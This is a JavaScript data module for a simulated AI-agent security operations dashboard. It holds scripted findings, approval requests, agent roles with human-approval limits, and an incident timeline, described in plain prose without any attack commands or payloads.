// Structured demo simulation data, constants, and cloud log presets

export const STATES = {
  predictive: { label: 'Predictive risk' },
  anomaly: { label: 'Security anomaly' },
  suspected: { label: 'Suspected compromise' },
  confirmed: { label: 'Confirmed incident' },
  resolved: { label: 'Resolved' },
};

export const RANK = { confirmed: 0, suspected: 1, anomaly: 2, predictive: 3, resolved: 4 };

export const FN = {
  monitor: ['Monitor', 'var(--blue)'],
  detect: ['Detect', 'var(--s-anomaly)'],
  respond: ['Respond', 'var(--s-suspected)'],
  fix: ['Fix', 'var(--s-resolved)'],
  predict: ['Predict and prevent', 'var(--s-predictive)'],
  govern: ['Govern', 'var(--teal)'],
  connect: ['Connect', 'var(--pink)'],
};

export const VIEW_FN = {
  overview: 'monitor',
  live: 'detect',
  findings: 'detect',
  incidents: 'respond',
  investigation: 'respond',
  patching: 'fix',
  prealert: 'predict',
  discovery: 'predict',
  paths: 'predict',
  network: 'predict',
  behaviour: 'predict',
  identitypaths: 'predict',
  agents: 'govern',
  approvals: 'govern',
  logs: 'govern',
  onboarding: 'connect',
};

export const NAV = [
  { group: 'Operate' },
  { id: 'prealert', label: 'Preemptive defence' },
  { id: 'overview', label: 'Overview' },
  { id: 'discovery', label: 'Asset discovery' },
  { id: 'findings', label: 'Findings' },
  { id: 'investigation', label: 'Investigation' },
  { id: 'live', label: 'Live operations' },
  { id: 'incidents', label: 'Incidents' },
  { id: 'patching', label: 'Patching' },
  { group: 'Prevent' },
  { id: 'paths', label: 'Knowledge Graph' },
  { id: 'network', label: 'Network defence' },
  { id: 'behaviour', label: 'Identity behaviour' },
  { id: 'identitypaths', label: 'Identity attack paths' },
  { group: 'Govern' },
  { id: 'agents', label: 'Agents' },
  { id: 'approvals', label: 'Approvals', badge: true },
  { id: 'logs', label: 'Logs' },
  { group: 'Set up' },
  { id: 'onboarding', label: 'Cloud & logs' },
];

export const CAT_C = {
  Identity: 'var(--s-predictive)',
  Cloud: 'var(--blue)',
  Workload: 'var(--teal)',
  Endpoint: 'var(--s-anomaly)',
  Network: 'var(--s-suspected)',
  Code: 'var(--pink)',
  Email: 'var(--dim)',
  Data: 'var(--s-resolved)',
  Deception: 'var(--s-confirmed)',
  Infra: 'var(--dim)',
  Other: 'var(--muted)',
};

export const PIPE_C = [
  'var(--s-anomaly)',
  'var(--s-predictive)',
  'var(--s-suspected)',
  'var(--s-suspected)',
  'var(--teal)',
  'var(--s-resolved)',
  'var(--s-resolved)',
  'var(--pink)',
];

export const TONE = {
  Prevent: 'blue',
  Harden: 'teal',
  Predict: 'violet',
  Detect: 'amber',
  Respond: 'orange',
  Recover: 'green',
  Learn: 'pink',
  Verify: 'green',
  Coordinate: 'blue',
};

export const TONE_VAR = {
  blue: 'var(--blue)',
  violet: 'var(--s-predictive)',
  amber: 'var(--s-anomaly)',
  orange: 'var(--s-suspected)',
  green: 'var(--s-resolved)',
  teal: 'var(--teal)',
  pink: 'var(--pink)',
  red: 'var(--s-confirmed)',
  grey: 'var(--dim)',
};

export const PHASES = [
  ['Prevent', 'Fix known flaws'],
  ['Harden', 'Shrink exposure'],
  ['Predict', 'Join weak signals'],
  ['Detect', 'Spot abnormal behaviour'],
  ['Respond', 'Investigate and contain'],
  ['Recover', 'Rebuild clean'],
  ['Learn', 'Improve detection'],
];

export const CAPS = [
  ['baseline', 'blue', 'Behavioural baselining', 'Learns what normal looks like for every identity, workload and service account, and catches slow drift that no rule describes.'],
  ['prealert', 'green', 'Pre-attack prevention', 'Closes exposed services, unused access and known flaws as soon as they appear, before anyone finds them.'],
  ['intel', 'violet', 'Predictive threat intelligence', 'Watches for lookalike domains, leaked credentials and campaigns against software you run.'],
  ['decoy', 'amber', 'Deception', 'Plants decoy credentials, records and hosts. No real user touches them, so one touch is a high-confidence signal.'],
  ['moving', 'orange', 'Moving target defence', 'Rotates credentials, rebuilds workloads and shifts addresses, so what an attacker learned goes stale.'],
  ['bound', 'blue', 'Bounded autonomy', 'Agents act alone only inside limits you set: reversible actions, a capped blast radius and a time box.'],
];

export const FINDINGS = {
  'F-1011': { state: 'resolved', kind: 'Increased exposure', title: 'Dormant administrator account in Entra ID', asset: 'Former contractor account', sources: 'Entra ID', evidence: 'No sign-in for the retention period. Account disabled and verified.', action: 'Closed with verification evidence.' },
  'F-1025': { state: 'resolved', kind: 'Increased exposure', title: 'Storage bucket was readable by anyone', asset: 'reports-archive bucket (AWS)', sources: 'AWS Config', evidence: 'Public access removed. A fresh check confirms the bucket is private.', action: 'Closed with verification evidence.' },
  'F-1031': { state: 'predictive', kind: 'Increased exposure', title: 'Public web server runs a version with a published CVE', asset: 'portal-web-02 (AWS, production)', sources: 'Trivy', evidence: 'The installed web server version is affected by a published CVE.', action: 'Being assessed.' },
  'F-1019': { state: 'predictive', kind: 'Increased exposure', title: 'Portal repository depends on a library with a known flaw', asset: 'customer-portal repository', sources: 'Dependabot', evidence: 'A fixed version is available. The affected function is called from the sign-in page.', action: 'Upgrade pull request drafted for review.' },
  'F-1037': { state: 'predictive', kind: 'Suspected targeting', title: 'A lookalike domain was registered for the company name', asset: 'Corporate domain', sources: 'Threat intelligence', evidence: 'The domain differs from the corporate domain by one character and already has mail records.', action: 'Warn staff and block the domain at the mail gateway.' },
  'F-1039': { state: 'predictive', kind: 'Predicted compromise', title: 'A leaked credential can reach the portal database', asset: 'Developer account, administrator role, portal-db', sources: 'Leak feed, Entra ID, AWS Config', evidence: 'The credential appeared in a leak feed. The same account holds an unused administrator role, and the database became publicly reachable after a configuration change.', action: 'Break the path: reset the credential, remove the role, restrict the database.', view: 'paths' },
  'F-1028': { state: 'anomaly', kind: 'Behavioural drift', title: 'A service account read a repository it has never accessed', asset: 'ci-deploy service account (GitHub)', sources: 'GitHub audit log', evidence: 'One signal only. No related identity or network event so far.', action: 'Investigation and Hunting Agent is checking related activity.' },
  'F-1042': { state: 'anomaly', kind: 'Suspected unknown threat', title: 'Portal web process started a shell and connected outward', asset: 'portal-web-01 (AWS, test)', sources: 'Falco', evidence: 'One runtime signal so far. Specialist agents are being created.', action: 'Under investigation.', view: 'investigation' },
};

export const APPROVALS = {
  'A-1': { title: 'Patch the web server on portal-web-02', why: 'F-1031. Production change, tested in staging.', by: 'Remediation Agent', finding: 'F-1031' },
  'A-2': { title: 'Remove the unused administrator role from the developer account', why: 'F-1039. The role has never been used and sits on a leaked credential.', by: 'Remediation Agent', finding: 'F-1039' },
  'A-3': { title: 'Restrict portal-db to the application subnet', why: 'F-1039. The database is reachable from the internet.', by: 'Remediation Agent', finding: 'F-1039' },
  'A-4': { title: 'Rebuild portal-web-01 from a clean image', why: 'F-1042. Approving also confirms the incident and completes recovery.', by: 'Investigation and Hunting Agent', finding: 'F-1042' },
  'A-5': { title: 'Block the outbound address and isolate portal-web-01', why: 'F-1042. Autonomous actions are paused, so containment needs a person.', by: 'Policy engine', finding: 'F-1042', contain: true },
};

export const AGENTS = [
  ['SOC Orchestrator', 'Opens cases, assigns agents and tracks state.', 'Read'],
  ['Asset and Telemetry Agent', 'Keeps the inventory current and flags silent log sources.', 'Read'],
  ['Threat Intelligence Agent', 'Tracks KEV, EPSS, advisories, lookalike domains and leaks.', 'Read'],
  ['Vulnerability and Exposure Agent', 'Finds known flaws, misconfigurations and public services.', 'Read'],
  ['Identity and Behaviour Agent', 'Compares identities and workloads against their baselines.', 'Read'],
  ['Attack Path Agent', 'Works out how weaknesses chain to a critical asset.', 'Read'],
  ['Risk and Correlation Agent', 'Joins weak signals into one finding and assigns its state.', 'Read'],
  ['Investigation and Hunting Agent', 'Investigates cases and hunts on a schedule without alerts.', 'Read'],
  ['Remediation Agent', 'Plans and carries out approved fixes and containment.', 'Write, scoped by policy'],
  ['Verification Agent', 'Rescans and confirms before a case closes.', 'Read'],
  ['Knowledge and Learning Agent', 'Stores cases and proposes detection improvements for review.', 'Read'],
];

export const AG_META = {
  'SOC Orchestrator': ['Coordinate', 'agents', 'Orchestrator', ['Case store', 'Agent registry'], 'Cannot touch cloud resources. It only assigns work and tracks state.'],
  'Asset and Telemetry Agent': ['Prevent', 'overview', 'Assets', ['AWS Config', 'Azure Resource Graph', 'Log health checks'], 'Read-only. Cannot change a resource.'],
  'Threat Intelligence Agent': ['Predict', 'intel', 'Threat intel', ['CISA KEV', 'EPSS', 'Leak feeds', 'Domain registrations'], 'Reads outside feeds only. Sends nothing out.'],
  'Vulnerability and Exposure Agent': ['Prevent', 'incidents', 'Exposure', ['Trivy', 'AWS Inspector', 'Defender for Cloud'], 'Scans only. Never exploits a flaw to prove it.'],
  'Identity and Behaviour Agent': ['Predict', 'baseline', 'Identity', ['Entra ID logs', 'CloudTrail', 'GitHub audit log'], 'Reads activity. Cannot reset or disable an identity.'],
  'Attack Path Agent': ['Predict', 'paths', 'Attack paths', ['Asset graph', 'IAM analyser'], 'Works on a model of the estate, never on live systems.'],
  'Risk and Correlation Agent': ['Detect', 'findings', 'Correlation', ['Finding store', 'Signal graph'], 'Raises a finding state only on evidence from two or more sources.'],
  'Investigation and Hunting Agent': ['Respond', 'investigation', 'Investigation', ['Falco', 'VPC Flow Logs', 'CloudTrail', 'Specialist agents'], 'Read-only. Asks for changes through approvals.'],
  'Remediation Agent': ['Respond', 'patching', 'Remediation', ['MCP tool gateway', 'Patch Manager', 'WAF', 'IAM'], 'The only agent that can write. Every call passes the policy engine.'],
  'Verification Agent': ['Recover', 'approvals', 'Verification', ['Scanners', 'Health checks'], 'Independent of the agent that made the change.'],
  'Knowledge and Learning Agent': ['Learn', 'logs', 'Learning', ['Case store', 'Detection rules repository'], 'Drafts rule changes. A person reviews them before they go live.'],
};

export const SPECIALISTS = ['Runtime agent', 'Network agent', 'Cloud agent', 'Threat intel agent', 'Process child agent'];

export const PHASE_LEVEL = { Prevent: 'INFO', Harden: 'INFO', Predict: 'NOTICE', Detect: 'ALERT', Respond: 'WARN', Recover: 'INFO', Learn: 'INFO' };
export const WHO_EVENT = {
  'Asset and Telemetry Agent': 'telemetry.inventory',
  'Vulnerability and Exposure Agent': 'exposure.scan',
  'Threat Intelligence Agent': 'intel.match',
  'Risk and Correlation Agent': 'risk.correlation',
  'Remediation Agent': 'remediation.action',
  'Identity and Behaviour Agent': 'behaviour.baseline',
  'Attack Path Agent': 'graph.attack_path',
  'Deception sensor': 'deception.decoy_touched',
  'Runtime detector': 'runtime.alert',
  'SOC Orchestrator': 'case.opened',
  'Runtime agent': 'specialist.finding',
  'Network agent': 'specialist.finding',
  'Cloud agent': 'specialist.finding',
  'Threat intel agent': 'specialist.finding',
  'Process child agent': 'specialist.finding',
  'Policy engine': 'policy.decision',
  'Verification Agent': 'verification.check',
  'Investigation and Hunting Agent': 'investigation.report',
  'Knowledge and Learning Agent': 'knowledge.stored',
};
export const STEP_FINDING = ['F-1031', 'F-1031', 'F-1031', 'F-1031', 'F-1031', 'F-1019', '', '', 'F-1037', 'F-1039', 'F-1039', 'F-1039', 'F-1039', 'F-1039', 'F-1028', '', '', 'F-1042', 'F-1042', 'F-1042', 'F-1042', 'F-1042', 'F-1042', 'F-1042', 'F-1042', 'F-1042', 'F-1042', 'F-1042', 'F-1042', '', 'F-1042'];

export function createInitialDemoState(tenantId = 't1') {
  const isRetail = tenantId === 't2';
  return {
    tenantId,
    step: 0,
    now: 'Day 1, 09:00',
    contained: false,
    requested: {},
    decided: {},
    scenariosRun: {},
    agentStatus: {},
    feed: [],
    logs: [],
    hist: [],
    findings: ['F-1025', 'F-1011'].map((id) => ({ id, ...FINDINGS[id] })),
    approvals: [],
    audit: [
      isRetail
        ? { what: 'Locked down store-pos-backups Azure Blob public access', how: 'Approved by SecOps', result: 'Verified' }
        : { what: 'Made the reports-archive bucket private', how: 'Approved by an analyst', result: 'Verified' },
    ],
    telemetry: (
      isRetail
        ? ['Azure Activity Logs', 'Defender for Cloud', 'GCP Audit Logs', 'Entra ID sign-in logs', 'POS Edge Telemetry', 'Falco K8s Runtime']
        : ['AWS CloudTrail', 'AWS GuardDuty', 'Azure activity logs', 'Entra ID sign-in logs', 'GitHub audit log', 'Falco runtime events']
    ).map((name) => ({ name, status: 'Reporting', ok: true })),
    baselines: isRetail
      ? [
          { name: 'vendor-ci-runner', text: 'Builds storefront containers in 2 pipelines, as usual.', status: 'Within baseline', ok: true },
          { name: 'checkout-api-01', text: 'Handles HTTPS checkout traffic only, as usual.', status: 'Within baseline', ok: true },
          { name: 'm.patel (Store Ops)', text: 'Signs in from regional store VPN, as usual.', status: 'Within baseline', ok: true },
          { name: 'cardholder-vault-sql', text: 'Accessed only by pos-settlement-sp, as usual.', status: 'Within baseline', ok: true },
        ]
      : [
          { name: 'ci-deploy service account', text: 'Reads 3 repositories, as usual.', status: 'Within baseline', ok: true },
          { name: 'portal-web-01', text: 'Runs only the portal process, as usual.', status: 'Within baseline', ok: true },
          { name: 'Developer account', text: 'Same sign-in country and working hours as usual.', status: 'Within baseline', ok: true },
          { name: 'portal-db', text: 'Queried only by the application, as usual.', status: 'Within baseline', ok: true },
        ],
    intel: [],
    decoys: isRetail
      ? [
          { name: 'Decoy POS settlement key', text: 'Planted in checkout-api staging config.', status: 'Untouched', ok: true },
          { name: 'Decoy loyalty export container', text: 'Unlinked Azure Blob decoy.', status: 'Untouched', ok: true },
          { name: 'Decoy VIP cardholder row', text: 'Canary token in cardholder-vault-sql.', status: 'Untouched', ok: true },
          { name: 'Decoy warehouse PLC', text: 'Passive OT honeypot on VLAN 40.', status: 'Untouched', ok: true },
        ]
      : [
          { name: 'Decoy administrator credential', text: 'Planted in the portal configuration.', status: 'Untouched', ok: true },
          { name: 'Decoy storage bucket', text: 'Named to look like finance backups.', status: 'Untouched', ok: true },
          { name: 'Decoy customer record', text: 'A canary row in portal-db.', status: 'Untouched', ok: true },
          { name: 'Decoy host', text: 'Listens on the application subnet.', status: 'Untouched', ok: true },
        ],
    moving: isRetail
      ? [
          { name: 'pos-settlement-sp secrets', text: 'Rotated every 12h via Entra Workload ID.', status: 'Scheduled', ok: true },
          { name: 'Checkout AKS pods', text: 'Recycled on rolling clean-image cadence.', status: 'Scheduled', ok: true },
          { name: 'Store kiosk bastion IP', text: 'Ephemeral JIT access via Azure Bastion.', status: 'Scheduled', ok: true },
          { name: 'PCI vault encryption keys', text: 'Managed HSM key rotation active.', status: 'Current', ok: true },
        ]
      : [
          { name: 'Application role credentials', text: 'Rotated on a short schedule.', status: 'Scheduled', ok: true },
          { name: 'Portal workloads', text: 'Rebuilt from a clean image, removing anything an intruder left.', status: 'Scheduled', ok: true },
          { name: 'Administration address', text: 'Shifted so a mapped address goes stale.', status: 'Scheduled', ok: true },
          { name: 'Database credentials', text: 'Replaced on every deployment.', status: 'Current', ok: true },
        ],
  };
}

export const SCRIPT = [
  { t: 'Day 1, 09:00', phase: 'Prevent', who: 'Asset and Telemetry Agent', text: 'Discovered portal-web-02, a new internet-facing server, and recorded its software.' },
  { t: 'Day 1, 09:04', phase: 'Prevent', who: 'Vulnerability and Exposure Agent', text: 'Found a web server version with a published CVE on portal-web-02.', action: 'raise', id: 'F-1031' },
  { t: 'Day 1, 09:05', phase: 'Prevent', who: 'Threat Intelligence Agent', text: 'Confirmed the CVE is in the CISA KEV catalogue with a high EPSS score.', action: 'kev_1031' },
  { t: 'Day 1, 09:06', phase: 'Prevent', who: 'Risk and Correlation Agent', text: 'Ranked F-1031 as immediate: public, production and exploited elsewhere.', action: 'patch', id: 'F-1031', patch: { action: 'Ranked immediate. A patch is being prepared.' } },
  { t: 'Day 1, 09:31', phase: 'Prevent', who: 'Remediation Agent', text: 'Tested the patch in staging and requested approval for production.', action: 'ask_1031' },
  { t: 'Day 1, 11:15', phase: 'Prevent', who: 'Vulnerability and Exposure Agent', text: 'Found a library with a known flaw in the customer-portal repository.', action: 'raise', id: 'F-1019' },
  { t: 'Day 1, 14:00', phase: 'Harden', who: 'Remediation Agent', text: 'Rotated the application role credentials on schedule.', action: 'moving', row: 'Application role credentials', status: 'Rotated today' },
  { t: 'Day 2, 02:00', phase: 'Harden', who: 'Remediation Agent', text: 'Rebuilt the portal workloads from a clean image on schedule.', action: 'moving', row: 'Portal workloads', status: 'Rebuilt today' },
  { t: 'Day 2, 08:12', phase: 'Predict', who: 'Threat Intelligence Agent', text: 'Saw a lookalike domain registered one character from the corporate domain.', action: 'lookalike' },
  { t: 'Day 2, 08:40', phase: 'Predict', who: 'Threat Intelligence Agent', text: 'Matched a credential in a leak feed to a developer account.', action: 'leak' },
  { t: 'Day 2, 08:41', phase: 'Predict', who: 'Identity and Behaviour Agent', text: 'Found the same developer holds an administrator role that has never been used.', action: 'dev_excess' },
  { t: 'Day 2, 08:55', phase: 'Predict', who: 'Vulnerability and Exposure Agent', text: 'Detected a configuration change that made portal-db reachable from the internet.' },
  { t: 'Day 2, 08:57', phase: 'Predict', who: 'Attack Path Agent', text: 'Linked three weak signals into one path from the leaked credential to portal-db.', action: 'raise', id: 'F-1039' },
  { t: 'Day 2, 09:02', phase: 'Predict', who: 'Remediation Agent', text: 'Reset the leaked credential under policy and requested approval for two production changes.', action: 'reset_1039' },
  { t: 'Day 2, 13:20', phase: 'Predict', who: 'Identity and Behaviour Agent', text: 'The ci-deploy service account read a repository it has never accessed.', action: 'ci_drift' },
  { t: 'Day 2, 16:45', phase: 'Predict', who: 'Asset and Telemetry Agent', text: 'Entra ID sign-in logs have gone silent. Flagged as a blind spot.', action: 'silent_entra' },
  { t: 'Day 3, 02:00', phase: 'Harden', who: 'Remediation Agent', text: 'Shifted the administration address on schedule.', action: 'moving', row: 'Administration address', status: 'Shifted today' },
  { t: 'Day 3, 10:14', phase: 'Detect', who: 'Deception sensor', text: 'The decoy administrator credential was used from portal-web-01.', action: 'decoy_touch' },
  { t: 'Day 3, 10:14', phase: 'Detect', who: 'Runtime detector', text: 'Flagged a shell started by the portal web process on portal-web-01.', action: 'runtime_1042' },
  { t: 'Day 3, 10:15', phase: 'Respond', who: 'SOC Orchestrator', text: 'Opened case F-1042 and created four specialist agents.' },
  { t: 'Day 3, 10:15', phase: 'Respond', who: 'Runtime agent', text: 'Confirmed the web application started a shell it never runs.' },
  { t: 'Day 3, 10:16', phase: 'Respond', who: 'Network agent', text: 'Found a new outbound connection to an unfamiliar address.' },
  { t: 'Day 3, 10:16', phase: 'Respond', who: 'Cloud agent', text: 'Saw the application role list storage buckets for the first time.' },
  { t: 'Day 3, 10:16', phase: 'Respond', who: 'Threat intel agent', text: 'Found no CVE and no known indicator. The flaw is unknown.' },
  { t: 'Day 3, 10:17', phase: 'Respond', who: 'Process child agent', text: 'Traced the shell back to one portal component.' },
  { t: 'Day 3, 10:18', phase: 'Respond', who: 'Risk and Correlation Agent', text: 'Joined five signals, including the decoy touch, and raised F-1042 to suspected compromise.', action: 'suspect_1042' },
  { t: 'Day 3, 10:18', phase: 'Respond', who: 'Policy engine', text: (paused) => (paused ? 'Autonomous actions are paused. Containment is waiting for a person.' : 'Allowed reversible containment: address blocked, workload isolated, role session revoked.'), action: 'policy_1042' },
  { t: 'Day 3, 10:19', phase: 'Respond', who: 'Verification Agent', text: (paused, S) => (S.contained ? 'Confirmed outbound traffic from portal-web-01 has stopped.' : 'Outbound traffic from portal-web-01 is still flowing. Containment has not been applied.') },
  { t: 'Day 3, 10:40', phase: 'Recover', who: 'Investigation and Hunting Agent', text: 'Delivered the case report and requested a rebuild from a clean image.', action: 'ask', id: 'A-4' },
  { t: 'Day 3, 11:05', phase: 'Recover', who: 'Asset and Telemetry Agent', text: 'Entra ID sign-in logs are reporting again.', action: 'entra_ok' },
  { t: 'Day 3, 11:30', phase: 'Learn', who: 'Knowledge and Learning Agent', text: 'Stored the case and drafted a detection rule for web processes that start a shell, for review.' },
];

export const R_NODES = [
  { id: 'orch', x: 250, y: 16, w: 260, c: true, t: 'SOC Orchestrator', s: 'Opens a case from the runtime alert' },
  { id: 'a0', x: 24, y: 122, w: 166, t: 'Runtime agent', s: 'Web app spawns a shell' },
  { id: 'a1', x: 206, y: 122, w: 166, t: 'Network agent', s: 'Outbound to unknown IP' },
  { id: 'a2', x: 388, y: 122, w: 166, t: 'Cloud agent', s: 'Role lists S3 buckets' },
  { id: 'a3', x: 570, y: 122, w: 166, t: 'Threat intel agent', s: 'No CVE, no known IOC' },
  { id: 'child', x: 24, y: 222, w: 166, t: 'Process child agent', s: 'Walks the process tree' },
  { id: 'corr', x: 24, y: 328, w: 216, t: 'Correlation engine', s: 'Finding: suspected compromise' },
  { id: 'pol', x: 272, y: 328, w: 216, t: 'Policy engine', s: 'Reversible containment allowed' },
  { id: 'cont', x: 520, y: 328, w: 216, t: 'Contain and verify', s: 'Block egress, isolate workload' },
];

export const R_EDGES = {
  spawn: 'M380 72V98M107 98H653M107 98V122M289 98V122M471 98V122M653 98V122',
  child: 'M107 178V222',
  ev: 'M289 178V304M471 178V304M653 178V304H107M107 278V328',
  pol: 'M240 356H272',
  cont: 'M488 356H520',
};

export const R_STEPS = [
  { who: 'Runtime detector', text: 'Flags a shell started by the portal web process.', n: ['orch'], state: 'anomaly' },
  { who: 'SOC Orchestrator', text: 'Opens a case and creates four specialist agents.', e: ['spawn'] },
  { who: 'Runtime agent', text: 'Confirms the web application started a shell it never runs.', n: ['a0'] },
  { who: 'Network agent', text: 'Finds a new outbound connection to an unfamiliar address.', n: ['a1'] },
  { who: 'Cloud agent', text: 'Sees the application role list storage buckets for the first time.', n: ['a2'] },
  { who: 'Threat intel agent', text: 'Finds no CVE and no known indicator. The flaw is unknown.', n: ['a3'] },
  { who: 'Process child agent', text: 'Traces the shell back to one portal component.', n: ['child'], e: ['child'] },
  { who: 'Correlation engine', text: 'Joins the evidence into one finding.', n: ['corr'], e: ['ev'], hot: 'corr', state: 'suspected' },
  { who: 'Policy engine', text: 'Allows reversible containment for a suspected compromise.', n: ['pol'], e: ['pol'] },
  { who: 'Verification Agent', text: 'Address blocked, workload isolated, outbound traffic stopped.', n: ['cont'], e: ['cont'], safe: 'cont', state: 'resolved', stateLabel: 'Contained and verified' },
];

export const FLOW_LANES = [
  ['Behavioural baselining', 'blue', 'baseline', 'Cloud and identity logs', 'CloudTrail, Entra ID, GitHub audit log', 'Identity and Behaviour Agent', 'Compares activity with its baseline', 'Drift signal', 'Security anomaly', 'Baselines'],
  ['Pre-attack prevention', 'green', 'prealert', 'Scanners and configuration', 'Trivy, AWS Config, Dependabot', 'Vulnerability and Exposure Agent', 'Finds flaws and open exposure', 'Exposure finding', 'Predictive risk', 'Exposure checks'],
  ['Predictive threat intelligence', 'violet', 'intel', 'Threat feeds', 'CISA KEV, EPSS, leak and domain feeds', 'Threat Intelligence Agent', 'Matches feeds to your own assets', 'Targeting signal', 'Suspected targeting', 'Intel matching'],
  ['Deception', 'amber', 'decoy', 'Decoys', 'Planted credentials, records and hosts', 'Deception sensor', 'Watches for any touch', 'Decoy touch', 'High-confidence signal', 'Decoy placement'],
  ['Moving target defence', 'orange', 'moving', 'Rotation schedule', 'Credentials, images, addresses', 'Remediation Agent', 'Rotates, rebuilds and shifts', 'Stale attacker knowledge', 'Persistence removed', 'Rotation'],
];

export const LIVE_NAME = {
  'Deception sensor': 'Deception Agent',
  'Remediation Agent': 'Hardening Agent',
  'Risk and Correlation Agent': 'Correlation Agent',
};

export const FLOW_INFO = {
  'Identity and Behaviour Agent': {
    lane: 'Behavioural baselining', tone: 'blue', ic: 'baseline', access: 'Read only',
    does: 'Learns what normal looks like for every identity and workload, and reports activity that leaves that baseline.',
    can: ['Build and refresh a baseline for each user, service account and workload', 'Flag a first-time country, address, hour or repository', 'Rate how far the behaviour is from normal', 'Send a drift signal to the Risk and Correlation Agent'],
    cannot: 'Reset, lock or disable an identity. It only reads activity.', tools: ['Entra ID logs', 'CloudTrail', 'GitHub audit log'],
  },
  'Vulnerability and Exposure Agent': {
    lane: 'Pre-attack prevention', tone: 'green', ic: 'prealert', access: 'Read only',
    does: 'Finds known flaws and open exposure before anyone can use them.',
    can: ['Scan images, hosts and dependencies for known flaws', 'Check cloud configuration for public or over-permissive resources', 'Raise an exposure finding that names the affected asset', 'Hand a fix plan to the patch pipeline'],
    cannot: 'Exploit a flaw to prove it, or change a resource.', tools: ['Trivy', 'AWS Inspector', 'Defender for Cloud'],
  },
  'Threat Intelligence Agent': {
    lane: 'Predictive threat intelligence', tone: 'violet', ic: 'intel', access: 'Read only',
    does: 'Watches for signs that someone is preparing an attack, and matches them to what you actually run.',
    can: ['Follow exploited-vulnerability lists, exploit probability scores, leak feeds and new domain registrations', 'Match each item to your software, domains and accounts', 'Raise a targeting signal before an attack starts', 'Answer lookups from the other agents'],
    cannot: 'Send your data to an outside feed. It only reads.', tools: ['CISA KEV', 'EPSS', 'Leak feeds', 'Domain registrations'],
  },
  'Deception sensor': {
    lane: 'Deception', tone: 'amber', ic: 'decoy', access: 'Read only',
    does: 'Watches planted credentials, records and hosts that no real user has a reason to touch.',
    can: ['Watch every decoy for a read, a sign-in or a connection', 'Raise a high-confidence signal on the first touch', 'Record who touched it, from where and with what'],
    cannot: 'Act against the intruder. It reports, and the policy engine decides.', tools: ['Decoy credentials', 'Decoy records', 'Decoy hosts'],
  },
  'Remediation Agent': {
    lane: 'Moving target defence', tone: 'orange', ic: 'moving', access: 'Write, scoped by policy',
    does: 'Keeps the estate changing so that what an attacker learned goes stale, and carries out approved fixes.',
    can: ['Rotate credentials and keys on a schedule', 'Rebuild workloads from a clean image', 'Shift addresses so mapped targets go stale', 'Apply containment that the policy engine allows'],
    cannot: 'Make a change that has not passed the policy engine. Production changes wait for a person.', tools: ['MCP tool gateway', 'Patch Manager', 'WAF', 'IAM'],
  },
  'Risk and Correlation Agent': {
    lane: 'Correlate', tone: 'violet', ic: 'paths', access: 'Read only',
    does: 'Joins weak signals from the five lanes into one finding and sets how serious it is.',
    can: ['Join signals that touch the same identity, asset or attack path', 'Set the state of a finding: predictive risk, anomaly, suspected or confirmed', 'Rank findings by exposure and by how important the asset is', 'Pass each finding to the policy engine'],
    cannot: 'Raise a finding to suspected on one source alone. It needs evidence from two or more.', tools: ['Finding store', 'Signal graph'],
  },
  'Policy engine': {
    lane: 'Decide', tone: 'teal', ic: 'bound', access: 'Fixed rules, not an AI agent',
    does: 'Decides what may happen to each finding. Its rules are written by people and no agent can change them.',
    can: ['Allow a reversible action to run without a person', 'Send a production change to the approval queue', 'Refuse an action that is outside the limits', 'Hold every action when autonomy is paused'],
    cannot: 'Be edited by an agent. Only a person can change the policy.', tools: ['Action allow-list', 'Approval queue', 'Autonomy switch'],
  },
  'Knowledge Base Agent': {
    lane: 'Learning loop', tone: 'pink', ic: 'kb', access: 'Read, and drafts for review', logAs: 'Knowledge and Learning Agent',
    does: 'Keeps the library of attack patterns, fixes and playbooks, and teaches the other agents from it.',
    can: ['Store each new attack as a pattern once the case is understood', 'Record every fix that was verified to work', 'Update baselines, exposure checks, intel matching, decoy placement and rotation', 'Draft new detection rules and playbooks'],
    cannot: 'Put a new rule live on its own. A person reviews each draft first.', tools: ['Case store', 'Pattern library', 'Detection rules repository'],
  },
};

export const LIVE_INFO = {
  'Identity and Behaviour Agent': { access: 'Read only', can: ['Read Azure Activity Log records, Windows logons and, when permitted, Entra sign-ins', 'Keep a baseline per identity and machine: hours, weekdays, addresses, countries, machines and operations', 'Judge every new record before learning it: a new country, a new address, an hour never active, a first visit to a machine', 'Raise an alert for a new country or two departures at once, and rate them with the model when it is on'], cannot: 'Reset, lock or disable an identity. It only reads activity.' },
  'Vulnerability and Exposure Agent': { access: 'Read only', can: ['Match the software inventory against the CISA list of exploited vulnerabilities', 'Read open security groups from a connected cloud account', 'Raise a weakness finding that names the asset', 'Start exposure validation and a patch plan for each one'], cannot: 'Scan or exploit anything itself, or change a resource.' },
  'Threat Intelligence Agent': { access: 'Read only', can: ['Download the CISA catalogue of exploited vulnerabilities every six hours', 'Look up the exploitation probability of a CVE from FIRST.org', 'Tell other agents whether an address was malicious before', 'Flag newly listed vulnerabilities that match what you run, when the model is on'], cannot: 'Send your data to an outside feed.' },
  'Deception sensor': { access: 'Read only', can: ['Keep the register of decoy names', 'Check every alert for a decoy name', 'Mark any alert that touches a decoy as hostile'], cannot: 'Create or place decoys in your systems. You register the names.' },
  'Remediation Agent': { access: 'Asks for changes, never makes them', can: ['Keep the schedule of credential rotations and rebuilds from the configuration', 'Ask the hub for each change when it is due', 'Add checks to make before and after, when the model is on'], cannot: 'Make a change itself. Each one goes through the policy engine, and is a dry run today.' },
  'Risk and Correlation Agent': { access: 'Read only', can: ['Join alerts that share a user, host, address or resource into one case', 'Watch each open case for related alerts for six hours', 'Join alerts that share no name on the model\'s judgement, when the model is on'], cannot: 'Close a case or choose an action.' },
  'Policy engine': { access: 'Fixed rules, not an AI agent', does: 'Fixed rules that decide whether each action is allowed, needs a person, or is refused.', can: ['Allow a reversible action when confidence is high enough', 'Send every other action to the approval queue', 'Refuse an action it does not know', 'Hold every action when autonomy is paused'], cannot: 'Be changed by an agent. Its limits are set in the backend configuration.' },
  'Knowledge Base Agent': { access: 'Read only', can: ['Store each confirmed attack as a pattern when its case closes', 'Record which response actions were used against it', 'Tell triage when a new alert matches a known pattern', 'Describe the pattern and its earliest signal, when the model is on'], cannot: 'Change a detection rule or take an action.' },
};

export const FLOW_IO = {
  'Risk and Correlation Agent': ['Signals from every lane', 'One joined finding', 'Policy engine'],
  'Policy engine': ['Findings and requested actions', 'Allow, ask a person, or refuse', 'The three outcomes'],
  'Knowledge Base Agent': ['Outcomes, cases and fixes', 'Patterns and updated checks', 'Every lane'],
};

export const AG_COLS = ['Entry point', 'Foothold', 'Privilege', 'Critical asset'];
export const AG_NODES = {
  leak: [0, 0, 'Leaked credential', 'Found in a leak feed'],
  net: [0, 1.5, 'Internet', 'Anyone, anywhere'],
